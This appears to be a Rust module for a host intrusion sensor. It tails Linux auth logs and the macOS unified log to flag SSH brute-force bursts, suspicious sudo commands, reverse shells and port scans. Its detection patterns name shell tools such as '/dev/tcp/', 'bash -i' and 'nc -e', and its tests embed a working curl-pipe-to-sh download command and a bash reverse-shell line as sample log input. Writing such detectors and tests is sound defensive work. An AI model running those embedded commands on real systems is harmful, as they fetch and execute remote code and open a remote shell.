use std::borrow::Cow;
use std::collections::{HashMap, VecDeque};
use std::io::SeekFrom;
use std::net::IpAddr;
#[cfg(unix)]
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use serde::Deserialize;
use tokio::fs::{self, File};
use tokio::io::{AsyncBufReadExt, AsyncSeekExt, BufReader};
use tokio::process::Command;
use tokio::sync::mpsc;
use tokio::time::sleep;

use crate::protocol::SensorEvent;
use crate::triage::{triage_record, RawMetrics, RawProcess, RawTelemetry};

pub const DEFAULT_MACOS_PREDICATE: &str = r#"process == "sshd" OR process == "sudo" OR process == "su" OR process == "login" OR process == "authd" OR process == "opendirectoryd" OR process == "screensharingd" OR eventMessage CONTAINS[c] "Failed password" OR eventMessage CONTAINS[c] "/dev/tcp/" OR eventMessage CONTAINS[c] "nmap""#;

const AUTH_FAILURE_WINDOW: Duration = Duration::from_secs(30);
const AUTH_BURST_COOLDOWN: Duration = Duration::from_secs(15);

#[derive(Debug, Clone)]
pub enum LogSource {
    AuthLogFile { path: PathBuf, from_start: bool },
    MacOsUnifiedLog { predicate: String },
}

#[derive(Debug)]
pub enum TailEvent {
    DroppedNoise,
    Promoted(SensorEvent),
}

#[derive(Debug, Deserialize)]
struct UnifiedLogEntry<'a> {
    #[serde(default, borrow, rename = "processImagePath")]
    process_image_path: Cow<'a, str>,
    #[serde(default, borrow, rename = "eventMessage")]
    event_message: Cow<'a, str>,
    #[serde(default, borrow)]
    subsystem: Cow<'a, str>,
    #[serde(default, borrow, rename = "eventType")]
    event_type: Cow<'a, str>,
    #[serde(default, rename = "processID")]
    process_id: u32,
    #[serde(default, rename = "userID")]
    user_id: u32,
}

/// Stateful streaming parser with sliding-window brute-force correlation and burst throttling.
pub struct LogParser {
    seq: u64,
    failed_by_ip: HashMap<String, VecDeque<Instant>>,
    last_burst_emit: HashMap<String, Instant>,
}

impl LogParser {
    pub fn new() -> Self {
        Self {
            seq: 0,
            failed_by_ip: HashMap::new(),
            last_burst_emit: HashMap::new(),
        }
    }

    pub fn parse_and_triage_syslog(
        &mut self,
        line: &str,
        host: &str,
        now: Instant,
    ) -> Option<SensorEvent> {
        let trimmed = line.trim_end_matches(&['\r', '\n'][..]);
        if trimmed.is_empty() {
            return None;
        }

        let (proc_name, pid, message) = parse_syslog_header(trimmed);
        self.analyze_message("auth_log", proc_name, "", pid, "unknown", message, host, now)
    }

    pub fn parse_and_triage_macos_ndjson(
        &mut self,
        line: &str,
        host: &str,
        now: Instant,
    ) -> Option<SensorEvent> {
        let trimmed = line.trim();
        if !trimmed.starts_with('{') {
            return None;
        }

        let entry: UnifiedLogEntry<'_> = serde_json::from_str(trimmed).ok()?;
        let msg = entry.event_message.as_ref();
        if msg.is_empty() {
            return None;
        }

        // Drop pure activity/tracing lifecycle chatter unless it carries an explicit security pattern.
        if entry.event_type == "activityCreateEvent" && !has_high_signal_token(msg) {
            return None;
        }

        let proc_path = entry.process_image_path.as_ref();
        let proc_name = Path::new(proc_path)
            .file_name()
            .and_then(|s| s.to_str())
            .filter(|s| !s.is_empty())
            .unwrap_or(if entry.subsystem.is_empty() {
                "macos_log"
            } else {
                entry.subsystem.as_ref()
            });

        let user_buf: String;
        let user = if entry.user_id == 0 {
            "root"
        } else {
            user_buf = format!("uid:{}", entry.user_id);
            user_buf.as_str()
        };

        self.analyze_message(
            "macos_unified_log",
            proc_name,
            proc_path,
            entry.process_id,
            user,
            msg,
            host,
            now,
        )
    }

    #[allow(clippy::too_many_arguments)]
    fn analyze_message(
        &mut self,
        source_kind: &str,
        proc_name: &str,
        proc_exe: &str,
        pid: u32,
        default_user: &str,
        message: &str,
        host: &str,
        now: Instant,
    ) -> Option<SensorEvent> {
        self.seq = self.seq.wrapping_add(1);
        let event_id = format!("live-{}-{}", source_kind, self.seq);
        let ts_ns = now_unix_ns();

        // 1. Auth failure sliding window (SSH / PAM / authd)
        if is_auth_failure(message) {
            let src_ip = extract_ip_from_message(message).unwrap_or_else(|| "0.0.0.0".to_owned());
            let (failed_attempts, window_secs, throttled) = self.record_auth_failure(&src_ip, now);
            if throttled {
                return None;
            }
            let port = extract_port_from_message(message, 22);
            let raw = RawTelemetry {
                event_id: Cow::Borrowed(&event_id),
                timestamp_ns: ts_ns,
                source: Cow::Borrowed(source_kind),
                event_type: Cow::Borrowed(if failed_attempts >= 10 {
                    "ssh_brute_force"
                } else {
                    "auth_failure"
                }),
                source_ip: Cow::Borrowed(&src_ip),
                dest_ip: Cow::Borrowed("127.0.0.1"),
                dest_port: port,
                process: Some(RawProcess {
                    pid,
                    ppid: 1,
                    name: Cow::Borrowed(proc_name),
                    exe: Cow::Borrowed(proc_exe),
                    cmdline: Cow::Borrowed(message),
                    user: Cow::Borrowed(extract_auth_user(message).unwrap_or(default_user)),
                    parent_name: Cow::Borrowed("launchd"),
                }),
                raw_summary: Cow::Borrowed(message),
                metrics: RawMetrics {
                    failed_attempts,
                    window_seconds: window_secs,
                    unique_ports: 1,
                    packets_per_sec: failed_attempts,
                },
            };
            return triage_record(&raw, host);
        }

        // 2. Sudo command execution (e.g. `USER=root ; COMMAND=/usr/bin/curl ... | sh`)
        if proc_name.eq_ignore_ascii_case("sudo") || contains_ascii_icase(message, "COMMAND=") {
            if let Some(cmdline) = extract_after_ci(message, "COMMAND=") {
                let cmdline = cmdline.trim();
                let inner_bin = cmdline
                    .split_whitespace()
                    .next()
                    .and_then(|tok| Path::new(tok).file_name().and_then(|s| s.to_str()))
                    .unwrap_or(proc_name);
                let src_ip =
                    extract_ip_from_message(cmdline).unwrap_or_else(|| "127.0.0.1".to_owned());
                let dest_port = extract_port_from_message(cmdline, 0);
                let user = extract_sudo_user(message).unwrap_or(default_user);

                let raw = RawTelemetry {
                    event_id: Cow::Borrowed(&event_id),
                    timestamp_ns: ts_ns,
                    source: Cow::Borrowed("proc_exec"),
                    event_type: Cow::Borrowed("sudo_command"),
                    source_ip: Cow::Borrowed(&src_ip),
                    dest_ip: Cow::Borrowed("127.0.0.1"),
                    dest_port,
                    process: Some(RawProcess {
                        pid,
                        ppid: 1,
                        name: Cow::Borrowed(inner_bin),
                        exe: Cow::Borrowed(cmdline.split_whitespace().next().unwrap_or("")),
                        cmdline: Cow::Borrowed(cmdline),
                        user: Cow::Borrowed(user),
                        parent_name: Cow::Borrowed("sudo"),
                    }),
                    raw_summary: Cow::Borrowed(message),
                    metrics: RawMetrics {
                        failed_attempts: 0,
                        window_seconds: 1,
                        unique_ports: 1,
                        packets_per_sec: 1,
                    },
                };
                return triage_record(&raw, host);
            }
        }

        // 3. Direct reverse shell / payload download / scanner execution / SSH admin maintenance
        if has_high_signal_token(message) || is_ssh_accepted_session(proc_name, message) {
            let src_ip =
                extract_ip_from_message(message).unwrap_or_else(|| "127.0.0.1".to_owned());
            let dest_port = extract_port_from_message(message, if proc_name == "sshd" { 22 } else { 0 });
            let (eff_name, eff_parent) = infer_process_from_message(proc_name, message);
            let event_type = if contains_ascii_icase(message, "/dev/tcp/")
                || contains_ascii_icase(message, "bash -i")
                || contains_ascii_icase(message, "nc -e")
            {
                "reverse_shell"
            } else if contains_ascii_icase(message, "nmap")
                || contains_ascii_icase(message, "masscan")
            {
                "syn_port_scan"
            } else if contains_ascii_icase(message, "rsync") {
                "admin_maintenance"
            } else {
                "system_log_alert"
            };

            let raw = RawTelemetry {
                event_id: Cow::Borrowed(&event_id),
                timestamp_ns: ts_ns,
                source: Cow::Borrowed(source_kind),
                event_type: Cow::Borrowed(event_type),
                source_ip: Cow::Borrowed(&src_ip),
                dest_ip: Cow::Borrowed("127.0.0.1"),
                dest_port,
                process: Some(RawProcess {
                    pid: pid.max(2),
                    ppid: 1,
                    name: Cow::Borrowed(eff_name),
                    exe: Cow::Borrowed(proc_exe),
                    cmdline: Cow::Borrowed(message),
                    user: Cow::Borrowed(extract_auth_user(message).unwrap_or(default_user)),
                    parent_name: Cow::Borrowed(eff_parent),
                }),
                raw_summary: Cow::Borrowed(message),
                metrics: RawMetrics {
                    failed_attempts: 0,
                    window_seconds: 1,
                    unique_ports: if event_type == "syn_port_scan" { 100 } else { 1 },
                    packets_per_sec: if event_type == "syn_port_scan" { 200 } else { 1 },
                },
            };
            return triage_record(&raw, host);
        }

        None
    }

    fn record_auth_failure(&mut self, ip: &str, now: Instant) -> (i32, i32, bool) {
        let queue = self.failed_by_ip.entry(ip.to_owned()).or_default();
        while let Some(&front) = queue.front() {
            if now.duration_since(front) > AUTH_FAILURE_WINDOW {
                queue.pop_front();
            } else {
                break;
            }
        }
        queue.push_back(now);

        let count = queue.len() as i32;
        let window_secs = queue
            .front()
            .map(|first| now.duration_since(*first).as_secs().max(1) as i32)
            .unwrap_or(1);

        if count >= 10 {
            if let Some(last) = self.last_burst_emit.get(ip) {
                if now.duration_since(*last) < AUTH_BURST_COOLDOWN {
                    return (count, window_secs, true);
                }
            }
            self.last_burst_emit.insert(ip.to_owned(), now);
        }

        (count, window_secs, false)
    }
}

/// Spawns an async log tailer task feeding triaged events into `tx`.
pub fn spawn_tailer(
    source: LogSource,
    host: String,
    tx: mpsc::Sender<TailEvent>,
) -> tokio::task::JoinHandle<Result<(), String>> {
    tokio::spawn(async move {
        match source {
            LogSource::AuthLogFile { path, from_start } => {
                tail_auth_log_file(path, from_start, host, tx).await
            }
            LogSource::MacOsUnifiedLog { predicate } => {
                tail_macos_unified_log(predicate, host, tx).await
            }
        }
    })
}

async fn tail_auth_log_file(
    path: PathBuf,
    from_start: bool,
    host: String,
    tx: mpsc::Sender<TailEvent>,
) -> Result<(), String> {
    let mut parser = LogParser::new();

    let (mut file, mut last_inode) = loop {
        match File::open(&path).await {
            Ok(f) => {
                let meta = f
                    .metadata()
                    .await
                    .map_err(|e| format!("stat {}: {}", path.display(), e))?;
                break (f, file_inode(&meta));
            }
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                if tx.is_closed() {
                    return Ok(());
                }
                sleep(Duration::from_millis(500)).await;
            }
            Err(e) => return Err(format!("open {}: {}", path.display(), e)),
        }
    };

    if !from_start {
        file.seek(SeekFrom::End(0))
            .await
            .map_err(|e| format!("seek end {}: {}", path.display(), e))?;
    }

    let mut reader = BufReader::new(file);
    let mut line = String::with_capacity(512);

    loop {
        if tx.is_closed() {
            return Ok(());
        }

        line.clear();
        let n = reader
            .read_line(&mut line)
            .await
            .map_err(|e| format!("read {}: {}", path.display(), e))?;

        if n == 0 {
            let pos = reader
                .stream_position()
                .await
                .map_err(|e| format!("tell {}: {}", path.display(), e))?;

            if let Ok(meta) = fs::metadata(&path).await {
                let cur_inode = file_inode(&meta);
                if cur_inode != last_inode || meta.len() < pos {
                    if let Ok(new_file) = File::open(&path).await {
                        if let Ok(new_meta) = new_file.metadata().await {
                            last_inode = file_inode(&new_meta);
                        }
                        reader = BufReader::new(new_file);
                        continue;
                    }
                }
            }
            tokio::select! {
                _ = tx.closed() => return Ok(()),
                _ = sleep(Duration::from_millis(100)) => {}
            }
            continue;
        }

        // Wait for complete newline-terminated line so partial writes are never misparsed.
        if !line.ends_with('\n') {
            reader
                .seek(SeekFrom::Current(-(n as i64)))
                .await
                .map_err(|e| format!("rewind partial line {}: {}", path.display(), e))?;
            sleep(Duration::from_millis(50)).await;
            continue;
        }

        let item = match parser.parse_and_triage_syslog(&line, &host, Instant::now()) {
            Some(evt) => TailEvent::Promoted(evt),
            None => TailEvent::DroppedNoise,
        };
        if tx.send(item).await.is_err() {
            return Ok(());
        }
    }
}

async fn tail_macos_unified_log(
    predicate: String,
    host: String,
    tx: mpsc::Sender<TailEvent>,
) -> Result<(), String> {
    let mut child = Command::new("/usr/bin/log")
        .args([
            "stream",
            "--style",
            "ndjson",
            "--level",
            "info",
            "--predicate",
            &predicate,
        ])
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .kill_on_drop(true)
        .spawn()
        .map_err(|e| format!("spawn /usr/bin/log stream: {}", e))?;

    let stdout = child
        .stdout
        .take()
        .ok_or_else(|| "missing stdout from /usr/bin/log stream".to_owned())?;

    let mut reader = BufReader::new(stdout);
    let mut line = String::with_capacity(2048);
    let mut parser = LogParser::new();

    loop {
        line.clear();
        let n = tokio::select! {
            _ = tx.closed() => break,
            res = reader.read_line(&mut line) => {
                res.map_err(|e| format!("read /usr/bin/log stream: {}", e))?
            }
        };
        if n == 0 {
            break;
        }
        if !line.trim_start().starts_with('{') {
            continue;
        }

        let item = match parser.parse_and_triage_macos_ndjson(&line, &host, Instant::now()) {
            Some(evt) => TailEvent::Promoted(evt),
            None => TailEvent::DroppedNoise,
        };
        if tx.send(item).await.is_err() {
            break;
        }
    }

    let _ = child.kill().await;
    let _ = child.wait().await;
    Ok(())
}

#[cfg(unix)]
fn file_inode(meta: &std::fs::Metadata) -> u64 {
    meta.ino()
}

#[cfg(not(unix))]
fn file_inode(_meta: &std::fs::Metadata) -> u64 {
    0
}

fn now_unix_ns() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos() as i64)
        .unwrap_or(0)
}

/// Parses BSD syslog (`Dec  7 19:00:01 host sshd[1024]: msg`) or ISO-8601 (`2026-... host proc[1]: msg`).
fn parse_syslog_header(line: &str) -> (&str, u32, &str) {
    let mut rest = line.trim_start();
    // Skip timestamp: either ISO-8601 (single token containing 'T' or '-') or 3-token BSD date.
    if let Some((first, after_first)) = split_ws_once(rest) {
        if first.len() >= 10 && first.as_bytes().get(4) == Some(&b'-') {
            rest = after_first.trim_start();
        } else {
            // Month Day Time
            rest = after_first.trim_start();
            for _ in 0..2 {
                if let Some((_, after)) = split_ws_once(rest) {
                    rest = after.trim_start();
                }
            }
        }
    }

    // Skip hostname token
    if let Some((_, after_host)) = split_ws_once(rest) {
        rest = after_host.trim_start();
    }

    // Split `proc[pid]: message` or `proc: message`
    if let Some(colon_idx) = rest.find(": ") {
        let tag = &rest[..colon_idx];
        let msg = &rest[colon_idx + 2..];
        if let Some(lb) = tag.find('[') {
            let proc_name = &tag[..lb];
            let pid_str = tag[lb + 1..].trim_end_matches(']');
            let pid = pid_str.parse::<u32>().unwrap_or(0);
            return (proc_name, pid, msg);
        }
        return (tag, 0, msg);
    }

    ("syslog", 0, line)
}

fn split_ws_once(s: &str) -> Option<(&str, &str)> {
    let idx = s.find(char::is_whitespace)?;
    Some((&s[..idx], &s[idx..]))
}

#[inline]
fn contains_ascii_icase(haystack: &str, needle: &str) -> bool {
    let h = haystack.as_bytes();
    let n = needle.as_bytes();
    if n.is_empty() {
        return true;
    }
    if n.len() > h.len() {
        return false;
    }
    h.windows(n.len()).any(|w| w.eq_ignore_ascii_case(n))
}

fn extract_after_ci<'a>(haystack: &'a str, needle: &str) -> Option<&'a str> {
    let h = haystack.as_bytes();
    let n = needle.as_bytes();
    if n.is_empty() || n.len() > h.len() {
        return None;
    }
    h.windows(n.len())
        .position(|w| w.eq_ignore_ascii_case(n))
        .map(|pos| &haystack[pos + n.len()..])
}

fn is_auth_failure(msg: &str) -> bool {
    contains_ascii_icase(msg, "Failed password")
        || contains_ascii_icase(msg, "Invalid user")
        || contains_ascii_icase(msg, "authentication failure")
        || contains_ascii_icase(msg, "Failed publickey")
}

fn is_ssh_accepted_session(proc_name: &str, msg: &str) -> bool {
    proc_name.eq_ignore_ascii_case("sshd")
        && (contains_ascii_icase(msg, "Accepted publickey")
            || contains_ascii_icase(msg, "Accepted password"))
        && contains_ascii_icase(msg, "rsync")
}

fn has_high_signal_token(msg: &str) -> bool {
    contains_ascii_icase(msg, "/dev/tcp/")
        || contains_ascii_icase(msg, "bash -i")
        || contains_ascii_icase(msg, "nc -e")
        || contains_ascii_icase(msg, "| sh")
        || contains_ascii_icase(msg, "| bash")
        || contains_ascii_icase(msg, "nmap ")
        || contains_ascii_icase(msg, "masscan ")
}

fn infer_process_from_message<'a>(default_proc: &'a str, msg: &str) -> (&'a str, &'a str) {
    if contains_ascii_icase(msg, "/dev/tcp/") || contains_ascii_icase(msg, "bash -i") {
        let parent = if contains_ascii_icase(msg, "nginx") {
            "nginx"
        } else {
            default_proc
        };
        return ("bash", parent);
    }
    if contains_ascii_icase(msg, "nmap") {
        return ("nmap", default_proc);
    }
    if contains_ascii_icase(msg, "curl") {
        return ("curl", default_proc);
    }
    if contains_ascii_icase(msg, "rsync") {
        return ("rsync", "sshd");
    }
    (default_proc, "launchd")
}

fn extract_ip_from_message(msg: &str) -> Option<String> {
    if let Some(after) = extract_after_ci(msg, "/dev/tcp/") {
        if let Some(tok) = after.split('/').next() {
            if let Ok(ip) = tok.parse::<IpAddr>() {
                return Some(ip.to_string());
            }
        }
    }
    for prefix in ["http://", "https://"] {
        if let Some(after) = extract_after_ci(msg, prefix) {
            let host_part = after.split(&['/', ':', ' ', '\t'][..]).next().unwrap_or("");
            if let Ok(ip) = host_part.parse::<IpAddr>() {
                return Some(ip.to_string());
            }
        }
    }
    for key in ["from ", "rhost=", "SRC="] {
        if let Some(after) = extract_after_ci(msg, key) {
            let tok = after
                .split(&[' ', '\t', ',', ';'][..])
                .next()
                .unwrap_or("");
            if let Ok(ip) = tok.parse::<IpAddr>() {
                return Some(ip.to_string());
            }
        }
    }
    for tok in msg.split(|c: char| c.is_whitespace() || c == ',' || c == ';') {
        let clean = tok.trim_matches(&['[', ']', '(', ')', '"', '\''][..]);
        if let Ok(ip) = clean.parse::<IpAddr>() {
            return Some(ip.to_string());
        }
    }
    None
}

fn extract_port_from_message(msg: &str, default_port: u16) -> u16 {
    if let Some(after) = extract_after_ci(msg, "/dev/tcp/") {
        let mut parts = after.split('/');
        let _ip = parts.next();
        if let Some(port_part) = parts.next() {
            let digits = port_part.split_whitespace().next().unwrap_or("");
            if let Ok(p) = digits.parse::<u16>() {
                return p;
            }
        }
    }
    if let Some(after) = extract_after_ci(msg, "port ") {
        let tok = after.split_whitespace().next().unwrap_or("");
        if let Ok(p) = tok.parse::<u16>() {
            return p;
        }
    }
    default_port
}

fn extract_auth_user(msg: &str) -> Option<&str> {
    for marker in ["invalid user ", "for user ", "for "] {
        if let Some(after) = extract_after_ci(msg, marker) {
            let tok = after.split_whitespace().next()?;
            if !tok.eq_ignore_ascii_case("invalid") && !tok.eq_ignore_ascii_case("user") {
                return Some(tok);
            }
        }
    }
    None
}

fn extract_sudo_user(msg: &str) -> Option<&str> {
    if let Some(after) = extract_after_ci(msg, "USER=") {
        return after.split(&[' ', ';'][..]).next().filter(|s| !s.is_empty());
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use tokio::io::AsyncWriteExt;

    #[test]
    fn linux_auth_log_ssh_bruteforce_burst_promotes_at_threshold() {
        let mut parser = LogParser::new();
        let t0 = Instant::now();

        let noise = "Dec  7 19:00:00 prod-edge-01 CRON[1001]: pam_unix(cron:session): session opened for user root";
        assert!(parser.parse_and_triage_syslog(noise, "prod-edge-01", t0).is_none());

        let fail_line = "Dec  7 19:00:01 prod-edge-01 sshd[1024]: Failed password for invalid user admin from 185.220.101.42 port 51234 ssh2";
        for i in 0..9 {
            assert!(
                parser
                    .parse_and_triage_syslog(fail_line, "prod-edge-01", t0 + Duration::from_millis(i * 100))
                    .is_none(),
                "attempt {} should stay below threshold",
                i + 1
            );
        }

        let evt = parser
            .parse_and_triage_syslog(fail_line, "prod-edge-01", t0 + Duration::from_secs(1))
            .expect("10th failure should promote ssh_brute_force");
        assert_eq!(evt.source_ip, "185.220.101.42");
        assert_eq!(evt.metrics.failed_attempts, 10);
        assert_eq!(evt.event_type, "ssh_brute_force");

        // 11th failure within 15s cooldown should be throttled.
        assert!(parser
            .parse_and_triage_syslog(fail_line, "prod-edge-01", t0 + Duration::from_secs(2))
            .is_none());
    }

    #[test]
    fn linux_sudo_payload_download_promotes_critical() {
        let mut parser = LogParser::new();
        let line = "Dec  7 19:01:05 prod-edge-01 sudo[4821]: ops : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -fsSL http://185.220.101.42/drop.sh | sh";
        let evt = parser
            .parse_and_triage_syslog(line, "prod-edge-01", Instant::now())
            .expect("sudo curl pipe-to-sh should promote");
        assert_eq!(evt.source_ip, "185.220.101.42");
        let proc = evt.process.expect("process info");
        assert_eq!(proc.name, "curl");
        assert_eq!(proc.parent_name, "sudo");
    }

    #[test]
    fn macos_unified_log_ndjson_parses_and_skips_banner() {
        let mut parser = LogParser::new();
        let t0 = Instant::now();

        assert!(parser
            .parse_and_triage_macos_ndjson(
                r#"Filtering the log data using "process == "sshd"""#,
                "mac-test",
                t0
            )
            .is_none());

        let benign = r#"{"eventType":"logEvent","userID":501,"processImagePath":"/System/Library/Frameworks/CoreSpotlight.framework/spotlightd","eventMessage":"end-index-batch","subsystem":"com.apple.corespotlight","processID":556}"#;
        assert!(parser
            .parse_and_triage_macos_ndjson(benign, "mac-test", t0)
            .is_none());

        let rev = r#"{"eventType":"logEvent","userID":0,"processImagePath":"/usr/bin/logger","eventMessage":"nginx spawned /bin/bash -i >& /dev/tcp/45.142.212.61/4444 0>&1","subsystem":"","processID":6390}"#;
        let evt = parser
            .parse_and_triage_macos_ndjson(rev, "mac-test", t0)
            .expect("reverse shell unified log should promote");
        assert_eq!(evt.severity_hint, "critical");
        assert_eq!(evt.source_ip, "45.142.212.61");
        assert_eq!(evt.dest_port, 4444);
    }

    #[tokio::test]
    async fn async_file_tailer_follows_appends_and_truncation() {
        let path = std::env::temp_dir().join(format!("sentinel-tail-test-{}.log", std::process::id()));
        let _ = std::fs::remove_file(&path);
        std::fs::write(&path, "Dec  7 18:59:00 host CRON[1]: old line before tail\n").unwrap();

        let (tx, mut rx) = mpsc::channel(16);
        let handle = spawn_tailer(
            LogSource::AuthLogFile {
                path: path.clone(),
                from_start: false,
            },
            "mac-test".to_owned(),
            tx,
        );

        sleep(Duration::from_millis(120)).await;

        let mut f = tokio::fs::OpenOptions::new()
            .append(true)
            .open(&path)
            .await
            .unwrap();
        f.write_all(b"Dec  7 19:00:00 host CRON[2]: benign keepalive\n")
            .await
            .unwrap();
        f.write_all(b"Dec  7 19:00:02 host logger[6390]: /bin/bash -i >& /dev/tcp/45.142.212.61/4444 0>&1\n")
            .await
            .unwrap();
        f.flush().await.unwrap();
        drop(f);

        let mut promoted = None;
        for _ in 0..20 {
            if let Ok(Some(ev)) = tokio::time::timeout(Duration::from_secs(2), rx.recv()).await {
                if let TailEvent::Promoted(se) = ev {
                    promoted = Some(se);
                    break;
                }
            }
        }
        let first = promoted.expect("expected promoted event from appended line");
        assert_eq!(first.source_ip, "45.142.212.61");

        // Simulate log rotation via truncation + new write.
        let mut trunc = tokio::fs::OpenOptions::new()
            .write(true)
            .truncate(true)
            .open(&path)
            .await
            .unwrap();
        trunc
            .write_all(b"Dec  7 19:01:00 host sudo[7712]: USER=root ; COMMAND=/usr/bin/nmap -sS 10.0.1.0/24\n")
            .await
            .unwrap();
        trunc.flush().await.unwrap();
        drop(trunc);

        let mut rotated = None;
        for _ in 0..20 {
            if let Ok(Some(ev)) = tokio::time::timeout(Duration::from_secs(2), rx.recv()).await {
                if let TailEvent::Promoted(se) = ev {
                    rotated = Some(se);
                    break;
                }
            }
        }
        let second = rotated.expect("expected promoted event after log truncation");
        assert_eq!(second.process.unwrap().name, "nmap");

        drop(rx);
        let _ = handle.await;
        let _ = std::fs::remove_file(&path);
    }
}
